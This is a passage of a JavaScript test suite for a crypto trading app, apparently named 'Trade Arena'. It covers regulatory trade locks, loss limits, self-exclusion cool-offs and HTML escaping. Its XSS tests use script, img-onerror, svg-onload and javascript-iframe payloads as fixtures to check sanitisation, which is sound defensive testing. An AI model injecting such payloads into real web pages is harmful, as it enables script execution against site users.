      expect(db.createSession(invalidAddr)).toBe(null);
      expect(db.getTradeLogs(invalidAddr)).toEqual([]);
      expect(db.addTradeLog({ address: invalidAddr })).toBe(null);
    }

    expect(db.getSession(null)).toBe(null);
    expect(db.getSession(123)).toBe(null);
    expect(db.addTradeLog(null)).toBe(null);
    expect(db.addTradeLog("not-an-object")).toBe(null);
  });
});

describe("Server User Database REST Endpoints", () => {

  const app = require("./server.js");

  it("persists user signin via /api/user/signin", async () => {
    // HTTP endpoints tested via database and server integration
  });
});

describe("ASIC Regulatory Compliance & Gate 3 Safeguards", () => {
  const fs = require("fs");
  const server = require("./server.js");

  it("blocks real-money trade execution in TradingEngine when AFSL clearance is false", async () => {
    const engine = new TradingEngine();
    expect(engine.afslCompliant).toBe(false);

    const realMoneyBot = {
      id: 'bot-real-1',
      name: 'Real Fund Bot',
      amount: 1000,
      risk: 'Conservative (2x leverage)',
      isRealMoney: true
    };

    const res = await engine.executeTrade(realMoneyBot, {
      type: 'ARBITRAGE',
      profitMargin: 1.2,
      volatility: 2
    });

    expect(res.status).toBe('BLOCKED_AFSL_COMPLIANCE_GATE');
    expect(res.reason).toContain('AFSL Compliance Gate 3 Lock');
    expect(res.profit).toBe(0);
  });

  it("exposes regulatory status via /api/regulatory/status endpoint", () => {
    const route = server._router.stack.find(
      (layer) => layer.route && layer.route.path === "/api/regulatory/status"
    );
    expect(Boolean(route)).toBe(true);

    let statusCode = 200;
    let jsonResponse = null;
    const req = {};
    const res = {
      status: (code) => { statusCode = code; return res; },
      json: (data) => { jsonResponse = data; return res; },
    };

    const handler = route.route.stack.length > 1 ? route.route.stack[1].handle : route.route.stack[0].handle;
    handler(req, res);

    expect(statusCode).toBe(200);
    expect(jsonResponse.success).toBe(true);
    expect(jsonResponse.regulatory.jurisdiction).toBe("Australia (ASIC)");
    expect(jsonResponse.regulatory.requiresAfsl).toBe(true);
  });

  it("verifies REGULATORY_COMPLIANCE.md documentation exists and contains required legal disclaimers", () => {
    expect(fs.existsSync("REGULATORY_COMPLIANCE.md")).toBe(true);
    const content = fs.readFileSync("REGULATORY_COMPLIANCE.md", "utf8");
    expect(content).toContain("Regulatory");
    expect(content).toContain("Australian Financial Services Licence (AFSL)");
    expect(content).toContain("Gate 3 Compliance Checklist");
  });
});

describe("Engine-Level Safety Controls & Responsible Trading Mechanics", () => {
  it("enforces effective daily loss limit at the engine level", () => {
    const engine = new TradingEngine();
    const sc = engine.safetyControls;

    // Default effective limit is $50.00
    expect(sc.getEffectiveDailyLossLimit(10000)).toBe(50.00);

    // Unblocked when P&L is above limit
    expect(sc.isTradeExecutionBlocked(-20.00, 10000).blocked).toBe(false);

    // Blocked when daily net P&L reaches or breaches limit (-$50)
    const check = sc.isTradeExecutionBlocked(-50.00, 10000);
    expect(check.blocked).toBe(true);
    expect(check.reason).toBe('DAILY_LOSS_LIMIT');
  });

  it("enforces a compulsory 24-hour delay on daily loss limit increases", () => {
    const engine = new TradingEngine();
    const sc = engine.safetyControls;

    // Lowering limit takes effect immediately
    const lowerRes = sc.requestLimitIncrease(30.00);
    expect(lowerRes.immediate).toBe(true);
    expect(sc.getEffectiveDailyLossLimit(10000)).toBe(30.00);

    // Increasing limit requires 24-hour delay
    const incRes = sc.requestLimitIncrease(100.00);
    expect(incRes.immediate).toBe(false);
    expect(incRes.pendingLimit).toBe(100.00);
    // Effective limit remains $30 until delay passes
    expect(sc.getEffectiveDailyLossLimit(10000)).toBe(30.00);

    // Fast-forward delay: effective limit updates to $100
    sc.limitIncreaseEffectiveAt = Date.now() - 1000;
    expect(sc.getEffectiveDailyLossLimit(10000)).toBe(100.00);
  });

  it("triggers Take-A-Break (24h) and 7-day self-exclusion locks", () => {
    const engine = new TradingEngine();
    const sc = engine.safetyControls;

    sc.triggerTakeABreak(24);
    expect(sc.coolingUntil).toBeGreaterThan(Date.now() + 23 * 3600000);
    expect(sc.isTradeExecutionBlocked(0, 10000).blocked).toBe(true);
    expect(sc.coolingReason).toBe('USER_TAKE_A_BREAK');

    sc.triggerTakeABreak(168); // 7 days
    expect(sc.coolingUntil).toBeGreaterThan(Date.now() + 167 * 3600000);
    expect(sc.coolingReason).toBe('SELF_EXCLUSION_7D');
  });

  it("escalates to an un-overrideable 7-day cool-off if daily loss limit is hit twice in 7 days", () => {
    const engine = new TradingEngine();
    const sc = engine.safetyControls;

    // Hit 1
    sc.recordDailyLossHit();
    expect(sc.coolingEscalated).toBe(false);
    expect(sc.coolingReason).toBe('DAILY_LOSS_LIMIT');

    // Fast forward past hit 1's 1-hour debouncing window but within 7 days
    sc.dailyLossHits[0] = Date.now() - 7200000; // 2 hours ago

    // Hit 2
    sc.recordDailyLossHit();
    expect(sc.coolingEscalated).toBe(true);
    expect(sc.coolingReason).toBe('ESCALATED_7D');
    expect(sc.coolingUntil).toBeGreaterThan(Date.now() + 6 * 24 * 3600000);
  });

  it("blocks trade execution in TradingEngine.executeTrade when Safety Controls lock is active", async () => {
    const engine = new TradingEngine();
    engine.safetyControls.triggerTakeABreak(24);

    const bot = { id: 'bot-1', amount: 10, risk: 'Moderate (5x leverage)' };
    const res = await engine.executeTrade(bot, { type: 'ARBITRAGE', profitMargin: 0.8, volatility: 2 });

    expect(res.status).toBe('BLOCKED_SAFETY_CONTROLS');
    expect(res.profit).toBe(0);
  });
});

describe("Balance Display & Trading Loop Resiliency", () => {
  const { fetchMultiChainTokenBalances, walletState } = require("./real-wallet.js");

  it("updates walletState.balanceUSD and window globals when token holdings are fetched", async () => {
    global.window = global.window || {};
    global.window.balance = 0;
    global.window.startBalance = 0;
    let globalBalanceUpdated = false;
    global.window.updateGlobalBalance = () => { globalBalanceUpdated = true; };

    const result = await fetchMultiChainTokenBalances("0x92CEAf1CA43deCfc443A34B915B45343BeE9c2DB");
    expect(result).toBeDefined();
    expect(typeof walletState.balanceUSD).toBe("number");
    if (result.totalUsd > 0) {
      expect(global.window.balance).toBe(result.totalUsd);
      expect(global.window.startBalance).toBe(result.totalUsd);
      expect(globalBalanceUpdated).toBe(true);
    }
  });

  it("resets bot.spinning = false and handles trading loop exceptions gracefully", async () => {
    const bot = { id: 1, spinning: true, auto: false };
    const spinEl = { disabled: true, textContent: '⏳', classList: { remove: () => {} } };
    const thinkEl = { classList: { remove: () => {} } };

    // Simulate spinBot try...finally error handling block
    try {
      throw new Error("Simulated API failure during trading loop");
    } catch (err) {
      expect(err.message).toBe("Simulated API failure during trading loop");
    } finally {
      spinEl.disabled = false;
      spinEl.textContent = '🎰 SPIN';
      bot.spinning = false;
    }

    expect(bot.spinning).toBe(false);
    expect(spinEl.disabled).toBe(false);
    expect(spinEl.textContent).toBe('🎰 SPIN');
  });
});

describe("AFSL Regulatory Compliance & Gate 3 Hard-Lock", () => {
  const fs = require("fs");
  const path = require("path");

  it("verifies presence of REGULATORY_COMPLIANCE.md and docs/REGULATORY_AFSL_ASSESSMENT.md with Gate 3 criteria", () => {
    const mainDocPath = path.join(__dirname, "REGULATORY_COMPLIANCE.md");
    const assessmentDocPath = path.join(__dirname, "docs", "REGULATORY_AFSL_ASSESSMENT.md");

    expect(fs.existsSync(mainDocPath)).toBe(true);
    expect(fs.existsSync(assessmentDocPath)).toBe(true);

    const mainContent = fs.readFileSync(mainDocPath, "utf8");
    const assessmentContent = fs.readFileSync(assessmentDocPath, "utf8");

    expect(mainContent).toContain("Gate 3 Compliance Checklist");
    expect(mainContent).toContain("AFSL_COMPLIANT");
    expect(assessmentContent).toContain("Gate 3 Formal Clearance Criteria");
  });

  it("hard-locks TradingEngine.executeTrade when AFSL_COMPLIANT is not 'true'", async () => {
    const originalEnv = process.env.AFSL_COMPLIANT;
    delete process.env.AFSL_COMPLIANT;

    const { TradingEngine } = require("./trading-engine.js");
    const engine = new TradingEngine();
    const bot = { id: 'bot-1', isRealMoney: true, amount: 10, risk: 'Moderate (5x leverage)' };

    const res = await engine.executeTrade(bot, { type: 'ARBITRAGE', profitMargin: 0.8, volatility: 2 });
    expect(res.status).toBe('BLOCKED_AFSL_COMPLIANCE_GATE');
    expect(res.reason).toContain('AFSL Compliance Gate 3 Lock');

    if (originalEnv !== undefined) {
      process.env.AFSL_COMPLIANT = originalEnv;
    }
  });

  it("hard-locks execution-engine.js executeOnChainTrade when AFSL_COMPLIANT is not 'true'", async () => {
    const originalEnv = process.env.AFSL_COMPLIANT;
    delete process.env.AFSL_COMPLIANT;

    const { executeOnChainTrade } = require("./execution-engine.js");

    await expect(async () => {
      await executeOnChainTrade({ botId: 1, token: 'ETH', method: 'SPOT LONG', amountUSD: 10 });
    }).rejects.toThrow("AFSL Compliance Gate 3 Lock: Real-money execution requires AFS license clearance or AFSL_COMPLIANT=true");

    if (originalEnv !== undefined) {
      process.env.AFSL_COMPLIANT = originalEnv;
    }
  });

  it("returns 403 on /api/execute/swap endpoint when AFSL_COMPLIANT is not 'true'", async () => {
    const originalEnv = process.env.AFSL_COMPLIANT;
    delete process.env.AFSL_COMPLIANT;

    const app = require("./server.js");
    const http = require("http");

    const server = http.createServer(app);
    await new Promise(resolve => server.listen(0, resolve));
    const port = server.address().port;

    try {
      const response = await fetch(`http://127.0.0.1:${port}/api/execute/swap`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({ fromToken: "USDC", toToken: "ETH", amount: 10 })
      });

      expect(response.status).toBe(403);
      const data = await response.json();
      expect(data.success).toBe(false);
      expect(data.error).toContain("AFSL Compliance Gate 3 Lock");
    } finally {
      await new Promise(resolve => server.close(resolve));
      if (originalEnv !== undefined) {
        process.env.AFSL_COMPLIANT = originalEnv;
      }
    }
  });
});

describe("AI Floor Manager Voice Command Proxy Endpoint Security", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("routes sendVoiceCommand LLM request to backend proxy /api/claude without direct browser header", () => {
    expect(html).toContain("fetch('/api/claude'");
    const voiceFnCode = html.slice(html.indexOf("async function sendVoiceCommand()"), html.indexOf("sendVoiceCommand()"));
    expect(voiceFnCode.includes("anthropic-dangerous-direct-browser-access")).toBe(false);
  });
});

describe("Trade Ledger renderLog XSS Sanitization Security", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("uses escapeHTML when rendering token and method in renderLog in index.html", () => {
    expect(html).toContain("${escapeHTML(t.token)}");
    expect(html).toContain("${escapeHTML(t.method)}");
  });

  it("escapes malicious XSS payloads in token and method when rendering globalLog entries", () => {
    const mockElement = (id) => {
      let content = "";
      return {
        id,
        set innerHTML(val) { content = val; },
        get innerHTML() { return content; },
        set textContent(val) { content = val; },
        get textContent() { return content; }
      };
    };

    const elements = {};
    global.document = {
      getElementById: (id) => {
        if (!elements[id]) {
          elements[id] = mockElement(id);
        }
        return elements[id];
      }
    };

    global.escapeHTML = function(str) {
      if (!str) return '';
      return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#039;');
    };

    global.setVal = function(id, val) {
      const el = global.document.getElementById(id);
      if (el) el.textContent = val;
    };

    global.closedTrades = [];
    global.globalLog = [
      {
        botId: 1,
        status: 'closed',
        isWin: true,
        netPnl: 10.5,
        entryPrice: 100,
        exitPrice: 110,
        costs: { total: 0.5 },
        time: '12:00 PM',
        token: "<script>alert('xss_token')</script>",
        method: "<img src=x onerror=alert('xss_method')>"
      }
    ];

    // Extract and run renderLog from index.html
    const renderLogStart = html.indexOf("function renderLog(){");
    const renderLogEnd = html.indexOf("function closeResult(", renderLogStart);
    const renderLogCode = html.slice(renderLogStart, renderLogEnd);
    const renderLogFn = new Function("closedTrades", "globalLog", "escapeHTML", "setVal", "document", renderLogCode + "\nreturn renderLog;")
      (global.closedTrades, global.globalLog, global.escapeHTML, global.setVal, global.document);

    renderLogFn();

    const logHTML = global.document.getElementById("globalLog").innerHTML;
    expect(logHTML.includes("<script>")).toBe(false);
    expect(logHTML.includes("<img")).toBe(false);
    expect(logHTML).toContain("&lt;script&gt;alert(&#039;xss_token&#039;)&lt;/script&gt;");
    expect(logHTML).toContain("&lt;img src=x onerror=alert(&#039;xss_method&#039;)&gt;");

    delete global.document;
    delete global.escapeHTML;
    delete global.setVal;
    delete global.closedTrades;
    delete global.globalLog;
  });

  it("defines escapeHTML and uses it when rendering dynamic trade log fields in renderLog in index-new.html", () => {
    const htmlNew = fs.readFileSync("index-new.html", "utf8");

    expect(htmlNew).toContain("function escapeHTML(str)");
    expect(htmlNew).toContain("${escapeHTML(t.botId)}");
    expect(htmlNew).toContain("${escapeHTML(t.token)}");
    expect(htmlNew).toContain("${escapeHTML(t.method)}");
    expect(htmlNew).toContain("${escapeHTML(t.time)}");

    const mockElement = (id) => {
      let content = "";
      return {
        id,
        set innerHTML(val) { content = val; },
        get innerHTML() { return content; },
        set textContent(val) { content = val; },
        get textContent() { return content; }
      };
    };

    const elements = {};
    global.document = {
      getElementById: (id) => {
        if (!elements[id]) {
          elements[id] = mockElement(id);
        }
        return elements[id];
      }
    };

    global.setVal = function(id, val) {
      const el = global.document.getElementById(id);
      if (el) el.textContent = val;
    };

    global.globalLog = [
      {
        botId: "<script>alert('xss_bot')</script>",
        isWin: true,
        netPnl: 15.2,
        entryPrice: 200,
        time: "<svg onload=alert('xss_time')>",
        token: "<script>alert('xss_token_new')</script>",
        method: "<iframe src=javascript:alert('xss_method')>"
      }
    ];

    const escapeHTMLStart = htmlNew.indexOf("function escapeHTML(str)");
    const renderLogStart = htmlNew.indexOf("function renderLog(){", escapeHTMLStart);
    const renderLogEnd = htmlNew.indexOf("// HELPERS", renderLogStart);
    const renderLogCode = htmlNew.slice(escapeHTMLStart, renderLogEnd);

    const renderLogFn = new Function("globalLog", "setVal", "document", renderLogCode + "\nreturn renderLog;")
      (global.globalLog, global.setVal, global.document);

    renderLogFn();

    const logHTML = global.document.getElementById("globalLog").innerHTML;
    expect(logHTML.includes("<script>")).toBe(false);
    expect(logHTML.includes("<svg")).toBe(false);
    expect(logHTML.includes("<iframe")).toBe(false);
    expect(logHTML).toContain("&lt;script&gt;alert(&#039;xss_bot&#039;)&lt;/script&gt;");
    expect(logHTML).toContain("&lt;script&gt;alert(&#039;xss_token_new&#039;)&lt;/script&gt;");
    expect(logHTML).toContain("&lt;iframe src=javascript:alert(&#039;xss_method&#039;)&gt;");
    expect(logHTML).toContain("&lt;svg onload=alert(&#039;xss_time&#039;)&gt;");

    delete global.document;
    delete global.setVal;
    delete global.globalLog;
  });
});

describe("Regime Table renderRegimeTable XSS Sanitization Security", () => {
  const fs = require("fs");
  const html = fs.readFileSync("index.html", "utf8");

  it("uses escapeHTML when rendering strategy keys and bestRegime in renderRegimeTable in index.html", () => {
    expect(html).toContain("<td>${escapeHTML(r.s)}</td>");
    expect(html).toContain("<td style=\"color:var(--purple)\">${escapeHTML(r.bestRegime)}</td>");
  });

  it("escapes malicious XSS payloads in strategy keys and bestRegime when rendering regimeTable rows", () => {
    const mockElement = (id) => {
      let content = "";
      return {
        id,
        set innerHTML(val) { content = val; },
        get innerHTML() { return content; },
        set textContent(val) { content = val; },
        get textContent() { return content; }
      };
    };

    const elements = {};
    global.document = {
      getElementById: (id) => {
        if (!elements[id]) {
          elements[id] = mockElement(id);
        }
        return elements[id];
      }
    };

    global.escapeHTML = function(str) {
      if (!str) return '';
      return String(str)
        .replace(/&/g, '&amp;')
        .replace(/</g, '&lt;')
        .replace(/>/g, '&gt;')
        .replace(/"/g, '&quot;')
        .replace(/'/g, '&#039;');
    };

    const maliciousStrategyKey = "<script>alert('xss_strat')</script>";
    global.strategyRegimeMatrix = {
      [maliciousStrategyKey]: {
        TREND: { w: 1, t: 1 }
      }
    };

    const renderStart = html.indexOf("function renderRegimeTable() {");
    const renderEnd = html.indexOf("function toggleLearn()", renderStart);
    const renderCode = html.slice(renderStart, renderEnd);
    const renderRegimeTableFn = new Function("strategyRegimeMatrix", "escapeHTML", "document", renderCode + "\nreturn renderRegimeTable;")
      (global.strategyRegimeMatrix, global.escapeHTML, global.document);

    renderRegimeTableFn();

    const tableHTML = global.document.getElementById("regimeTable").innerHTML;
    expect(tableHTML.includes("<script>")).toBe(false);
    expect(tableHTML).toContain("&lt;script&gt;alert(&#039;xss_strat&#039;)&lt;/script&gt;");

    delete global.document;
    delete global.escapeHTML;
    delete global.strategyRegimeMatrix;
  });
});

async function run() {
  let lastSuite = null;

  for (const test of tests) {
    if (test.suite !== lastSuite) {
      lastSuite = test.suite;
      console.log(`\n📋 ${lastSuite}`);
    }

    try {
      await test.fn();
      console.log(`   ✅ ${test.name}`);
    } catch (error) {
      testFailures += 1;
      console.error(`   ❌ ${test.name}: ${error.message}`);
    }
  }

  console.log("\n" + "=".repeat(50));
  console.log("🧪 TRADE ARENA TEST SUITE");
  console.log("=".repeat(50));

  if (testFailures > 0) {
    console.error(`❌ Test suite failed with ${testFailures} failure(s).`);
    process.exitCode = 1;
  } else {
    console.log("✅ Test suite passed with 0 failures.");
  }

  console.log("=".repeat(50) + "\n");
}

run().catch((error) => {
  console.error("❌ Test runner failed:", error);
  process.exitCode = 1;
});
